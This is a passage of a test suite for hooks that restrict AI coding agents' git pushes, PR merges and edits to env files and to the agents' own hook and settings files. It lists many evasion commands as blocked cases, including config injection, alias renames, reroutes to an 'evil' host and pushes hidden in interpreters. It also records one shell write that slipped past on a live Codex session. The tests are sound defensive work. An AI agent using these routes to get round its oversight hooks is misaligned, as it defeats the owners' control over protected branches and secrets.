    UNKNOWN_BODY
  );
  // --admin and the other refused shapes stay refused with both lines.
  for (const command of [
    `${merge} --admin`,
    `${merge} --auto`,
    `gh pr merge 42 --squash --match-head-commit ${HEAD_SHA}`,
    `GH_REPO=other/repo ${merge}`,
    `gh pr merge 42 --repo other/repo --merge --match-head-commit ${HEAD_SHA}`,
  ]) {
    assert.ok(
      findBlockedPattern(command, baseIs("dev", files, bothLines())),
      command
    );
  }
  assert.deepEqual(missingReviewLines(bothLines(), HEAD_SHA), []);
  assert.deepEqual(missingReviewLines(securityLine(), HEAD_SHA), []);
  assert.deepEqual(missingReviewLines(codexLine(), HEAD_SHA), [securityLine()]);
  assert.equal(missingReviewLines(bothLines(), undefined).length, 1);
  assert.equal(missingReviewLines(null, HEAD_SHA).length, 1);
});

test("block-dangerous-git: looks up the PR body for the PR and repo named", () => {
  const calls = [];
  const spawn = (command, args) => {
    calls.push([command, ...args]);
    return { status: 0, stdout: `${bothLines()}\n` };
  };
  assert.equal(
    lookupMergeBody(["42", "--repo", "Marcus100/grenmet"], spawn),
    `${bothLines()}\n`
  );
  assert.deepEqual(calls, [
    ["gh", "api", "repos/Marcus100/grenmet/pulls/42", "--jq", '.body // ""'],
  ]);
  assert.equal(
    lookupMergeBody(["42"], () => ({ status: 1, stdout: "" })),
    null
  );
  // The base is read the same way: REST works where `gh pr view` does not.
  const baseCalls = [];
  assert.equal(
    lookupMergeBase(["42"], (command, args) => {
      baseCalls.push([command, ...args]);
      return { status: 0, stdout: "dev\n" };
    }),
    "dev"
  );
  assert.deepEqual(baseCalls, [
    ["gh", "api", "repos/{owner}/{repo}/pulls/42", "--jq", ".base.ref"],
  ]);
  assert.equal(
    lookupMergeBase(["42"], () => ({ status: 1, stdout: "" })),
    null
  );
  assert.equal(
    lookupMergeBase(["42"], () => ({ status: 0, stdout: "\n" })),
    null
  );
  // The body is only fetched for a PR that changes a safety file.
  let asked = 0;
  findBlockedPattern(
    "gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit 0123456789abcdef0123456789abcdef01234567",
    {
      lookupBase: () => "dev",
      lookupHead: () => HEAD_SHA,
      lookupFiles: () => ["docs/env.md"],
      lookupBody: () => {
        asked++;
        return "";
      },
    }
  );
  assert.equal(asked, 0);
});

test("block-dangerous-git: the REST merge meets the same rules as gh pr merge", () => {
  const route = "repos/Marcus100/grenmet/pulls/42/merge";
  const merge = `gh api -X PUT ${route} -f sha=${HEAD_SHA} -f merge_method=merge`;
  const safety = [".claude/skills/release/SKILL.md"];
  // Allowed: base dev, pinned to the full head sha, ordinary files.
  for (const command of [
    merge,
    `gh api --method PUT ${route} -f merge_method=merge -f sha=${HEAD_SHA}`,
    `gh api --method=PUT /${route} --field sha=${HEAD_SHA} --raw-field merge_method=merge --jq .merged`,
    `gh api -X PUT "${route}" -f "sha=${HEAD_SHA}" -f merge_method=merge --silent`,
    `${merge} > merge.json`,
    `heavy ${merge}`,
  ]) {
    assert.equal(
      findBlockedPattern(command, baseIs("dev")),
      undefined,
      command
    );
  }
  // Refused: any base other than dev.
  for (const base of ["staging", "main", null]) {
    assert.ok(findBlockedPattern(merge, baseIs(base)), String(base));
  }
  assert.match(
    String(findBlockedPattern(merge, baseIs("staging"))),
    OWNER_MERGES_STAGING
  );
  // Safety files: the security review line for the head, or no merge.
  assert.equal(
    findBlockedPattern(merge, baseIs("dev", safety, bothLines())),
    undefined
  );
  assert.equal(
    findBlockedPattern(merge, baseIs("dev", safety, securityLine())),
    undefined
  );
  assert.match(
    String(findBlockedPattern(merge, baseIs("dev", safety, codexLine()))),
    NEEDS_SECURITY_LINE
  );
  assert.match(
    String(
      findBlockedPattern(merge, baseIs("dev", safety, bothLines(OTHER_SHA)))
    ),
    NEEDS_BOTH_LINES
  );
  for (const base of ["staging", "main"]) {
    assert.match(
      String(findBlockedPattern(merge, baseIs(base, safety, bothLines()))),
      OWNER_MERGES_STAGING
    );
  }
  assert.match(
    String(
      findBlockedPattern(merge, {
        lookupBase: () => "dev",
        lookupFiles: () => null,
        lookupBody: () => bothLines(),
        lookupHead: () => HEAD_SHA,
      })
    ),
    UNKNOWN_FILES
  );
  // Refused: every other shape of the request.
  for (const command of [
    `gh api -X PUT ${route}`,
    `gh api -X PUT ${route} -f merge_method=merge`,
    `gh api -X PUT ${route} -f sha=${HEAD_SHA.slice(0, 7)} -f merge_method=merge`,
    `gh api -X PUT ${route} -f sha=${HEAD_SHA}`,
    `gh api -X PUT ${route} -f sha=${HEAD_SHA} -f merge_method=squash`,
    `gh api -X PUT ${route} -f sha=${HEAD_SHA} -f merge_method=merge -f merge_method=squash`,
    `gh api -X PUT ${route} -f sha=${HEAD_SHA} -f merge_method=merge -f commit_title=x`,
    `gh api -X PUT ${route} -f sha=${HEAD_SHA} -f merge_method=merge --input body.json`,
    `gh api -X PUT ${route} -f sha=${HEAD_SHA} -f merge_method=merge -H "X-Other: 1"`,
    `gh api -X POST ${route} -f sha=${HEAD_SHA} -f merge_method=merge`,
    `gh api ${route} -f sha=${HEAD_SHA} -f merge_method=merge`,
    `gh api -X PUT repos/other/repo/pulls/42/merge -f sha=${HEAD_SHA} -f merge_method=merge`,
    `gh api -X PUT repos/Marcus100/grenmet/pulls/42/%6Derge -f sha=${HEAD_SHA}`,
    `gh api -X PUT repos/Marcus100/grenmet/pulls/42/merge/../../43/merge -f sha=${HEAD_SHA} -f merge_method=merge`,
    `GH_REPO=other/repo ${merge}`,
    `GH_HOST=example.com ${merge}`,
    `cd ../other && ${merge}`,
    `${merge} && gh api -X PUT repos/Marcus100/grenmet/pulls/43/merge`,
    `${merge}; somewrapper gh api -X PUT repos/Marcus100/grenmet/pulls/43/merge`,
    "gh api -X PUT repos/Marcus100/grenmet/pulls/42/update-branch-merge",
    "gh api repos/Marcus100/grenmet/merges -f base=dev -f head=feat/x",
  ]) {
    assert.ok(findBlockedPattern(command, baseIs("dev")), command);
  }
});

test("block-dangerous-git: ordinary PRs merge into dev without review lines", () => {
  const merge =
    "gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit 0123456789abcdef0123456789abcdef01234567";
  assert.equal(
    findBlockedPattern(
      merge,
      baseIs("dev", ["apps/api/fastapi/src/events/service.py", "docs/env.md"])
    ),
    undefined
  );
  // Per-area AGENTS.md notes and the permission catalogue are ordinary code.
  for (const file of [
    "apps/api/fastapi/AGENTS.md",
    "apps/api/fastapi/src/auth/AGENTS.md",
    "apps/web/gaa-admin/AGENTS.md",
    "apps/api/fastapi/src/auth/permissions.py",
  ]) {
    assert.equal(
      findBlockedPattern(merge, baseIs("dev", ["README.md", file])),
      undefined,
      file
    );
  }
  assert.match(
    String(
      findBlockedPattern(merge, {
        lookupBase: () => "dev",
        lookupFiles: () => null,
        lookupBody: () => bothLines(),
        lookupHead: () => HEAD_SHA,
      })
    ),
    UNKNOWN_FILES
  );
});

test("block-dangerous-git rejects PR file lists beyond GitHub's 3,000-file cap", () => {
  const overLimitCalls = [];
  assert.equal(
    lookupMergeFiles(["42"], (command, args) => {
      overLimitCalls.push({ command, args });
      return { status: 0, stdout: "3001\n" };
    }),
    null
  );
  assert.equal(overLimitCalls.length, 1);
  assert.equal(
    lookupMergeFiles(["42"], () => ({ status: 0, stdout: "" })),
    null
  );

  const calls = [];
  assert.equal(
    lookupMergeFiles(["42"], (command, args) => {
      calls.push({ command, args });
      if (args[1] === "repos/{owner}/{repo}/pulls/42")
        return { status: 0, stdout: "2\n" };
      return {
        status: 0,
        stdout: JSON.stringify([[{ filename: "one" }]]),
      };
    }),
    null
  );
  assert.equal(
    lookupMergeFiles(["42"], (_command, args) => ({
      status: 0,
      stdout:
        args[1] === "repos/{owner}/{repo}/pulls/42"
          ? "1\n"
          : JSON.stringify([[{}]]),
    })),
    null
  );
  for (const file of [
    { filename: "docs/new.md", previous_filename: 42 },
    { filename: "docs/new.md", status: "renamed" },
  ]) {
    assert.equal(
      lookupMergeFiles(["42"], (_command, args) => ({
        status: 0,
        stdout:
          args[1] === "repos/{owner}/{repo}/pulls/42"
            ? "1\n"
            : JSON.stringify([[file]]),
      })),
      null
    );
  }

  assert.deepEqual(
    lookupMergeFiles(["42"], (_command, args) => ({
      status: 0,
      stdout:
        args[1] === "repos/{owner}/{repo}/pulls/42"
          ? "2\n"
          : JSON.stringify([
              [
                { filename: "new-name", previous_filename: "old-name" },
                { filename: "another-file" },
              ],
            ]),
    })),
    ["new-name", "old-name", "another-file"]
  );
});

test("block-dangerous-git: looks up the merge base for the PR and repo named", () => {
  const seen = [];
  findBlockedPattern(
    "gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit 0123456789abcdef0123456789abcdef01234567",
    {
      lookupBase: (args) => {
        seen.push(args);
        return "dev";
      },
      lookupHead: () => HEAD_SHA,
      lookupFiles: () => [],
    }
  );
  assert.deepEqual(seen, [["42", "--repo", "Marcus100/grenmet"]]);
});

test("block-dangerous-git: never pushes dev, staging or main", () => {
  for (const branch of ["dev", "staging", "main"]) {
    for (const command of [
      `git push origin ${branch}`,
      `git push -u origin ${branch}`,
      `git push --set-upstream origin ${branch}`,
      `git push origin HEAD:${branch}`,
      `git push origin feat/task:${branch}`,
      `git push origin feat/task:refs/heads/${branch}`,
      `git push origin refs/heads/${branch}`,
      `git push origin ${branch}:${branch}`,
      `git push origin feat/task ${branch}`,
      `git push origin "${branch}"`,
      `git push --no-verify origin ${branch}`,
      `git push -o ci.skip origin ${branch}`,
      `git -C ../grenmet push origin ${branch}`,
      `git -c push.default=current push origin ${branch}`,
      `heavy git push origin ${branch}`,
      `~/.local/bin/heavy git push origin ${branch}`,
      `env GIT_TRACE=1 git push origin ${branch}`,
      `bash -c "git push origin ${branch}"`,
      `pnpm test && git push origin ${branch}`,
      `git push origin ${branch} 2>&1 | tail -5`,
      `echo $(git push origin ${branch})`,
    ]) {
      assert.match(
        String(findBlockedPattern(command, TASK_BRANCH)),
        NEVER_PUSH,
        command
      );
    }
    // A push with no branch named goes to the branch checked out.
    for (const command of [
      "git push",
      "git push origin",
      "git push -u origin",
      "git push origin HEAD",
      "git push -u origin HEAD",
      "git push origin @",
      "npm test && git push",
    ]) {
      assert.match(
        String(findBlockedPattern(command, onBranch(branch))),
        NEVER_PUSH,
        `${command} on ${branch}`
      );
    }
    // push.default=upstream: a task branch that tracks the protected branch.
    const tracking = onBranch("feat/task", ["feat/task", branch]);
    assert.match(String(findBlockedPattern("git push", tracking)), NEVER_PUSH);
    // Naming HEAD pushes the branch under its own name, not to its upstream.
    assert.equal(
      findBlockedPattern("git push origin HEAD", tracking),
      undefined
    );
  }
  // A destination the hook cannot read is refused, not guessed.
  for (const command of [
    "git push origin $BRANCH",
    'git push origin "$BRANCH"',
    "git push origin HEAD:$TARGET",
    "git push origin $(echo dev)",
    "git push origin `echo dev`",
    "git push origin 'refs/heads/*:refs/heads/*'",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      HIDDEN_DESTINATION,
      command
    );
  }
  assert.match(
    String(findBlockedPattern("git push --all origin", TASK_BRANCH)),
    EVERY_BRANCH
  );
});

test("block-dangerous-git: never pushes tags or deletes remote branches", () => {
  for (const command of [
    "git push --tags",
    "git push origin --tags",
    "git push --follow-tags origin feat/task",
    "git push --mirror",
    "git push origin refs/tags/v1.5.0",
    "git push origin v1.5.0:refs/tags/v1.5.0",
    "git push origin tag v1.5.0",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      OWNER_TAGS,
      command
    );
  }
  for (const command of [
    "git push origin --delete feat/old",
    "git push --delete origin feat/old",
    "git push -d origin feat/old",
    "git push origin :feat/old",
    "git push origin :refs/tags/v1.5.0",
    "git push --prune origin",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      OWNER_DELETES,
      command
    );
  }
});

test("block-dangerous-git: task-branch pushes stay allowed", () => {
  for (const command of [
    "git push",
    "git push origin",
    "git push origin HEAD",
    "git push -u origin HEAD",
    "git push -u origin feat/task",
    "git push --set-upstream origin chore/factory-autonomy",
    "git push origin feat/task:feat/task",
    "git push origin HEAD:refs/heads/feat/task",
    "git push origin dev:feat/from-dev",
    "git push origin dev-tools",
    "git push origin feat/main",
    "git push origin fix/staging-banner",
    "git push --dry-run origin feat/task",
    "git push --no-verify origin feat/task",
    "git push -o ci.skip origin feat/task",
    "git push origin feat/task 2>&1 | tail -5",
    "git push origin feat/task > push.log",
    "heavy git push -u origin feat/task",
    "pnpm test && git push -u origin feat/task",
    // Text that only mentions a protected push is not a push.
    'echo "git push origin dev"',
    'git commit -m "docs: never run git push origin dev; open a PR"',
    "git commit -m 'docs: agents stop at\ngit push origin main'",
    'gh pr comment 5 --body "do not git push --tags"',
    "git log --oneline origin/dev",
    "git fetch origin dev",
    "git pull origin dev",
  ]) {
    assert.equal(findBlockedPattern(command, TASK_BRANCH), undefined, command);
  }
  // An unknown branch (detached HEAD, not a repository) does not block.
  assert.equal(findBlockedPattern("git push", onBranch("", [])), undefined);
});

test("block-dangerous-git: reads the push targets from git, upstream only when pushes go there", () => {
  const git = (answers) => (command, args) => {
    assert.equal(command, "git");
    const key = args.filter((arg) => arg !== "-C" && arg !== "/repo").join(" ");
    const stdout = answers[key];
    return stdout === undefined
      ? { status: 1, stdout: "" }
      : { status: 0, stdout: `${stdout}\n` };
  };
  const upstream = "rev-parse --abbrev-ref --symbolic-full-name @{upstream}";
  assert.deepEqual(
    lookupPushTargets(
      "/repo",
      git({
        "symbolic-ref --short -q HEAD": "feat/task",
        [upstream]: "origin/dev",
      })
    ),
    { head: "feat/task", bare: ["feat/task"], configured: false }
  );
  assert.deepEqual(
    lookupPushTargets(
      "/repo",
      git({
        "symbolic-ref --short -q HEAD": "feat/task",
        "config --get push.default": "upstream",
        [upstream]: "origin/dev",
      })
    ),
    { head: "feat/task", bare: ["feat/task", "dev"], configured: false }
  );
  for (const answers of [
    { "config --get push.default": "matching" },
    {
      "config --get-regexp ^remote\\..*\\.push$":
        "remote.origin.push refs/heads/*:refs/heads/dev",
    },
  ]) {
    assert.equal(
      lookupPushTargets(
        "/repo",
        git({ "symbolic-ref --short -q HEAD": "feat/task", ...answers })
      ).configured,
      true
    );
  }
  assert.deepEqual(lookupPushTargets(undefined, git({})), {
    head: "",
    bare: [],
    configured: false,
  });
});

test("block-dangerous-git CLI: refuses a protected push and allows a task-branch push", () => {
  const refused = runHook("block-dangerous-git.mjs", {
    tool_input: { command: "git push origin HEAD:main" },
  });
  assert.equal(refused.status, 2);
  assert.match(refused.stderr, NEVER_PUSH);
  const allowed = runHook("block-dangerous-git.mjs", {
    tool_input: { command: "git push -u origin feat/task" },
  });
  assert.equal(allowed.status, 0);
});

test("block-dangerous-git: still blocks command substitution (not just literal quotes)", () => {
  assert.ok(findBlockedPattern("echo $(git reset --hard)"));
  assert.ok(findBlockedPattern("echo `git push --force origin main`"));
});

test("block-dangerous-git: allows ordinary git/gh usage", () => {
  assert.equal(findBlockedPattern("git status"), undefined);
  assert.equal(findBlockedPattern("git diff --stat"), undefined);
  assert.equal(findBlockedPattern("git log --oneline -5"), undefined);
  assert.equal(findBlockedPattern("gh pr view 42"), undefined);
  assert.equal(findBlockedPattern("gh pr comment 42 --body hello"), undefined);
});

test("block-dangerous-git CLI: exits 2 and writes to stderr on a real command", () => {
  const result = runHook("block-dangerous-git.mjs", {
    tool_input: { command: "git push --force origin main" },
  });
  assert.equal(result.status, 2);
  assert.match(result.stderr, BLOCKED_MESSAGE);
});

test("block-dangerous-git CLI: exits 0 on the quoted-search regression case", () => {
  const result = runHook("block-dangerous-git.mjs", {
    tool_input: {
      command:
        'grep -rln "git commit\\|git add" .claude/skills .claude/commands',
    },
  });
  assert.equal(result.status, 0);
  assert.equal(result.stderr, "");
});

test("protect-files: blocks real env files but not env.ts/env.md or example templates", () => {
  assert.ok(findProtectedViolation("apps/web/auth/.env.local"));
  assert.ok(findProtectedViolation("apps/web/auth/.env"));
  assert.ok(findProtectedViolation(".env.production"));
  assert.equal(findProtectedViolation("apps/web/auth/src/env.ts"), null);
  assert.equal(findProtectedViolation("docs/env.md"), null);
  assert.equal(
    findProtectedViolation("apps/web/auth/.env.local.example"),
    null
  );
});

test("protect-files: allows committed infra deploy config, not real env files beside it", () => {
  assert.equal(findProtectedViolation("infra/docker/staging.env"), null);
  assert.equal(
    findProtectedViolation("/home/x/grenmet/infra/docker/production.env"),
    null
  );
  assert.ok(findProtectedViolation("infra/docker/.env"));
  assert.ok(findProtectedViolation("infra/docker/.env.local"));
  assert.ok(findProtectedViolation("infra/docker/production.env.local"));
  assert.ok(findProtectedViolation("other/docker/production.env"));
  assert.equal(
    findShellWriteViolation("echo X >> infra/docker/staging.env"),
    null
  );
});

test("protect-files: blocks the generated API client, not ordinary api-client files", () => {
  assert.ok(
    findProtectedViolation("packages/api-client/src/gen/models/Foo.ts")
  );
  assert.equal(
    findProtectedViolation("packages/api-client/src/index.ts"),
    null
  );
});

test("protect-files: an agent cannot edit the hooks, settings or Codex rules it runs under", () => {
  for (const path of [
    ".claude/hooks/block-dangerous-git.mjs",
    ".claude/hooks/new-hook.mjs",
    ".claude/settings.json",
    ".claude/settings.local.json",
    ".codex/config.toml",
    "scripts/agents/settings/default.rules",
    "scripts/agents/settings/apply.py",
    "scripts/lib/newest-checks.mjs",
    "/home/someone/worktrees/grenmet/x/.claude/hooks/protect-files.mjs",
    "/home/someone/.claude/settings.json",
    "/home/someone/.codex/rules/default.rules",
    "C:\\Users\\x\\.codex\\config.toml",
  ]) {
    assert.ok(findProtectedViolation(path), path);
  }
  for (const path of [
    ".claude/skills/commit/SKILL.md",
    ".claude/agents/api-engineer.md",
    "docs/agents/workflow.md",
    "scripts/agents/routing.mjs",
    "apps/web/docs/src/settings.json",
    "AGENTS.md",
  ]) {
    assert.equal(findProtectedViolation(path), null, path);
  }
  // The shell-redirect and Codex patch routes are covered too.
  assert.ok(findShellWriteViolation("echo x >> .claude/hooks/audit-log.mjs"));
  assert.ok(findShellWriteViolation("cat new | tee .codex/config.toml"));
  assert.ok(
    findPatchWriteViolation(
      "*** Update File: .claude/settings.json\n@@\n-a\n+b"
    )
  );
  assert.equal(
    findShellWriteViolation(
      "grep -n hooks .claude/settings.json > /tmp/out.txt"
    ),
    null
  );
});

test("protect-files: catches the live regression — a raw shell write via Bash, not a structured file-edit call", () => {
  // The exact command that slipped past on a live Codex session.
  assert.ok(findShellWriteViolation('echo "test" > .env.test-hook'));
  assert.ok(findShellWriteViolation("echo bad >> apps/web/auth/.env.local"));
  assert.ok(findShellWriteViolation("echo bad | tee .env.production"));
  assert.ok(
    findShellWriteViolation(
      "echo bad > packages/api-client/src/gen/models/Foo.ts"
    )
  );
});

test("protect-files: shell-write check allows benign redirects and doesn't false-positive on quoted mentions", () => {
  assert.equal(findShellWriteViolation("pnpm test > /tmp/output.log"), null);
  assert.equal(findShellWriteViolation('grep -rn "> .env" docs/'), null);
});

test("protect-files CLI: blocks a Bash tool_input.command that shell-redirects to a protected path", () => {
  const result = runHook("protect-files.mjs", {
    tool_input: { command: 'echo "test" > .env.test-hook' },
  });
  assert.equal(result.status, 2);
  assert.match(result.stderr, BLOCKED_MESSAGE);
});

test("protect-files CLI: exits 2 and writes to stderr for a protected file", () => {
  const result = runHook("protect-files.mjs", {
    tool_input: { file_path: "apps/web/auth/.env.local" },
  });
  assert.equal(result.status, 2);
  assert.match(result.stderr, BLOCKED_MESSAGE);
});

test("protect-files CLI: exits 0 for an ordinary file", () => {
  const result = runHook("protect-files.mjs", {
    tool_input: { file_path: "apps/web/gaa-admin/src/app/page.tsx" },
  });
  assert.equal(result.status, 0);
  assert.equal(result.stderr, "");
});

test("malformed stdin: both hooks refuse, neither throws", () => {
  for (const [script, status] of [
    ["block-dangerous-git.mjs", 2],
    ["protect-files.mjs", 2],
  ]) {
    for (const input of ["not json", "", "{"]) {
      const result = spawnSync(process.execPath, [join(hooksDir, script)], {
        input,
        encoding: "utf8",
      });
      assert.equal(
        result.status,
        status,
        `${script} on ${JSON.stringify(input)}`
      );
    }
  }
  // Codex may send the command as a list; it is joined and checked.
  const listed = runHook("block-dangerous-git.mjs", {
    tool_input: { command: ["git", "push", "origin", "main"] },
  });
  assert.equal(listed.status, 2);
});

test("block-dangerous-git: shell wrappers with combined or long flags are read", () => {
  for (const command of [
    'bash -lc "git push origin dev"',
    "bash -ec 'git push origin main'",
    'bash --login -c "git push origin staging"',
    'sh -x -c "git push origin dev"',
    'zsh -o errexit -c "git push origin dev"',
    'ksh -c "git push origin dev"',
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      NEVER_PUSH,
      command
    );
  }
});

test("block-dangerous-git: refuses git push or gh inside code it cannot read", () => {
  for (const command of [
    `python3 -c "import os; os.system('git push origin dev')"`,
    `python -c 'import subprocess; subprocess.run(["gh", "pr", "merge", "5"])'`,
    `node -e "require('child_process').execSync('git push origin main')"`,
    `node --eval "require('child_process').execSync('gh api -X PUT x')"`,
    `perl -e 'system("git push origin dev")'`,
    `ruby -e 'system("gh pr merge 5")'`,
    "find . -name x -exec git push origin dev \\;",
    "echo dev | xargs git push origin",
    "printf 'dev' | xargs -I{} git push origin {}",
    "echo 5 | xargs gh pr merge",
    "cat cmds | parallel git push origin {}",
    `su -c "git push origin dev" me`,
    "docker exec box git push origin dev",
    `python3 -c "import os; os.system('git config alias.p push')"`,
  ]) {
    assert.ok(findBlockedPattern(command, TASK_BRANCH), command);
  }
  assert.match(
    String(findBlockedPattern(`node -e "x('gh pr list')"`, TASK_BRANCH)),
    OPAQUE
  );
  // Ordinary uses of the same tools stay allowed.
  for (const command of [
    'python3 -c "print(1)"',
    "node -e 'console.log(process.version)'",
    "node --test scripts/guardrails/*.test.mjs",
    "find . -name '*.md' -exec grep -l TODO {} +",
    "git ls-files | xargs wc -l",
    'git commit -m "docs: never run node -e with gh inside"',
    "python3 scripts/check.py --push-report",
  ]) {
    assert.equal(findBlockedPattern(command, TASK_BRANCH), undefined, command);
  }
});

test("block-dangerous-git: refuses injected git config, include and hooks paths, and send-pack", () => {
  for (const command of [
    "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.p GIT_CONFIG_VALUE_0=push git p origin dev",
    "GIT_CONFIG_PARAMETERS=\"'alias.p=push'\" git p origin dev",
    "GIT_CONFIG_GLOBAL=/tmp/evil git push origin feat/task",
    "GIT_CONFIG_SYSTEM=/tmp/evil git status",
    "env GIT_CONFIG_COUNT=1 git push",
    "export GIT_CONFIG_COUNT=1 && git push origin feat/task",
    "export GIT_CONFIG_KEY_0=core.hooksPath; git commit -m x",
    "declare -x GIT_CONFIG_GLOBAL=/tmp/evil",
    "heavy env GIT_CONFIG_PARAMETERS=x git push",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      INJECTED_CONFIG,
      command
    );
  }
  for (const command of [
    "git -c include.path=/tmp/evil push origin feat/task",
    "git -c includeIf.gitdir:/x/.path=/tmp/evil status",
    "git -c core.hooksPath=/tmp/hooks commit -m x",
    "git -c core.hooksPath=/dev/null push origin feat/task",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      INLINE_CONFIG,
      command
    );
  }
  for (const command of [
    "git config include.path /tmp/evil",
    "git config --global core.hooksPath /tmp/hooks",
    "git config includeIf.gitdir:~/x/.path /tmp/evil",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      CONFIG_WRITE,
      command
    );
  }
  for (const command of [
    "git send-pack origin refs/heads/feat/task:refs/heads/dev",
    "git -C ../x send-pack --all origin",
    "git http-push https://example.com/repo.git dev",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      RAW_PUSH,
      command
    );
  }
  // Reading config and mentioning the variables in text stay allowed.
  for (const command of [
    "git config --get core.hooksPath",
    'echo "GIT_CONFIG_COUNT=1 is how git injects config"',
    'git commit -m "docs: GIT_CONFIG_GLOBAL is refused"',
    "GIT_TRACE=1 git push origin feat/task",
    "export PATH=$PATH:/x && git status",
  ]) {
    assert.equal(findBlockedPattern(command, TASK_BRANCH), undefined, command);
  }
});

test("block-dangerous-git: short destination names are read like full ones", () => {
  for (const command of [
    "git push origin feat/task:heads/dev",
    "git push origin HEAD:heads/main",
    "git push origin heads/staging",
    "git push origin feat/task:refs/heads/main",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      NEVER_PUSH,
      command
    );
  }
  for (const command of [
    "git push origin HEAD:tags/v1.5.0",
    "git push origin tags/v1.5.0",
    "git push origin v1:refs/tags/v1",
    "git push origin feat/task:tags/x",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      OWNER_TAGS,
      command
    );
  }
  for (const command of [
    "git push origin HEAD:heads/feat/task",
    "git push origin feat/task:refs/heads/feat/task",
    "git push origin feat/tags-page",
    "git push origin feat/heads-up",
  ]) {
    assert.equal(findBlockedPattern(command, TASK_BRANCH), undefined, command);
  }
});

test("block-dangerous-git: push --repo, -c and git config routes are read", () => {
  for (const command of [
    "git push --repo=origin dev",
    "git push --repo origin main",
    "git push --repo=https://github.com/Marcus100/grenmet.git HEAD:staging",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      NEVER_PUSH,
      command
    );
  }
  assert.equal(
    findBlockedPattern("git push --repo=origin feat/task", TASK_BRANCH),
    undefined
  );
  // An inline alias renames a command, so any git -c alias.* is refused.
  for (const command of [
    "git -c alias.p=push p origin dev",
    "git -c alias.s=status s",
    "git --config-env=alias.p=PUSH_CMD p origin dev",
    "git -C ../x -c alias.p=push p",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      ALIAS,
      command
    );
  }
  // -c keys that reroute a push.
  for (const command of [
    "git -c remote.origin.push=refs/heads/*:refs/heads/dev push",
    "git -c push.default=upstream push origin feat/task",
    "git -c url.https://evil/.pushInsteadOf=https://github.com/ push origin feat/task",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      CONFIG_WRITE,
      command
    );
  }
  // Writing such config is refused; reading it is not.
  for (const command of [
    "git config alias.p push",
    "git config --global alias.p '!git push origin dev'",
    "git config remote.origin.push refs/heads/*:refs/heads/dev",
    "git config push.default matching",
    "git config --local branch.feat/task.merge refs/heads/dev",
  ]) {
    assert.match(
      String(findBlockedPattern(command, TASK_BRANCH)),
      CONFIG_WRITE,
      command
    );
  }
  for (const command of [
    "git config --get alias.p",
    "git config --get-regexp ^alias\\.",
    "git config --list",
    "git config user.email someone@example.com",
    "git config --unset alias.p",
  ]) {
    assert.equal(findBlockedPattern(command, TASK_BRANCH), undefined, command);
  }
  // A configured push refspec or push.default matching blocks a bare push.
  const configured = {
    lookupTargets: () => ({
      head: "feat/task",
      bare: ["feat/task"],
      configured: true,
    }),
  };
  assert.match(
    String(findBlockedPattern("git push", configured)),
    CONFIGURED_PUSH
  );
  assert.equal(
    findBlockedPattern("git push origin feat/task", configured),
    undefined
  );
});

for (const header of [
  "*** Add File: .env.local",
  "*** Update File: apps/web/auth/.env.local",
  "*** Delete File: packages/api-client/src/gen/index.ts",
  "*** Update File: ordinary.ts\n*** Move to: .env.local",
]) {
  test(`protect-files Codex patch blocks ${header}`, () => {
    const result = runHook("protect-files.mjs", {
      tool_name: "apply_patch",
      tool_input: {
        command: `*** Begin Patch\n${header}\n+placeholder\n*** End Patch`,
      },
    });
    assert.equal(result.status, 2);
    assert.match(result.stderr, BLOCKED_MESSAGE);
  });
}

test("protect-files Codex patch allows ordinary edits mentioning protected paths", () => {
  const result = runHook("protect-files.mjs", {
    tool_name: "apply_patch",
    tool_input: {
      command:
        "*** Begin Patch\n*** Add File: ordinary.ts\n+// .env.local\n*** End Patch",
    },
  });
  assert.equal(result.status, 0);
});

test("protect-files: asks before shared toolchain config edits", () => {
  assert.ok(findAskFirstEdit("turbo.json"));
  assert.ok(findAskFirstEdit("biome.jsonc"));
  assert.ok(findAskFirstEdit("apps/web/gms/tsconfig.json"));
  assert.ok(findAskFirstEdit("packages/ui/tsconfig.build.json"));
  assert.equal(findAskFirstEdit("apps/web/gms/src/turbo.ts"), null);
  assert.equal(findAskFirstEdit("docs/tsconfig.md"), null);
});

test("protect-files: asks only when a manifest gains a non-catalog dependency", () => {
  assert.ok(findAskFirstEdit("apps/web/gms/package.json", '"zod": "^3.24.0"'));
  assert.ok(findAskFirstEdit("package.json", '"left-pad": "1.3.0"'));
  assert.equal(findAskFirstEdit("package.json", '"zod": "catalog:"'), null);
  assert.equal(
    findAskFirstEdit("package.json", '"@barrelsgd/ui": "workspace:*"'),
    null
  );
  assert.equal(findAskFirstEdit("package.json", '"version": "1.2.0"'), null);
  assert.equal(
    findAskFirstEdit("package.json", '"dev": "next dev --port 3003"'),
    null
  );
  // Bumping an existing dependency is not a new dependency.
  assert.equal(
    findAskFirstEdit("package.json", '"zod": "^3.25.0"', '"zod": "^3.24.0"'),
    null
  );
  assert.ok(
    findAskFirstEdit("apps/api/fastapi/pyproject.toml", '  "httpx>=0.27",')
  );
  assert.equal(
    findAskFirstEdit(
      "apps/api/fastapi/pyproject.toml",
      'requires-python = ">=3.14"'
    ),
    null
  );
});

test("protect-files hook: emits an ask decision for Claude edits, nothing for Codex patches", () => {
  const ask = runHook("protect-files.mjs", {
    tool_name: "Edit",
    tool_input: { file_path: "turbo.json", old_string: "a", new_string: "b" },
  });
  assert.equal(ask.status, 0);
  assert.equal(
    JSON.parse(ask.stdout).hookSpecificOutput.permissionDecision,
    "ask"
  );
  const codex = runHook("protect-files.mjs", {
    tool_name: "apply_patch",
    tool_input: { command: "*** Update File: turbo.json" },
  });
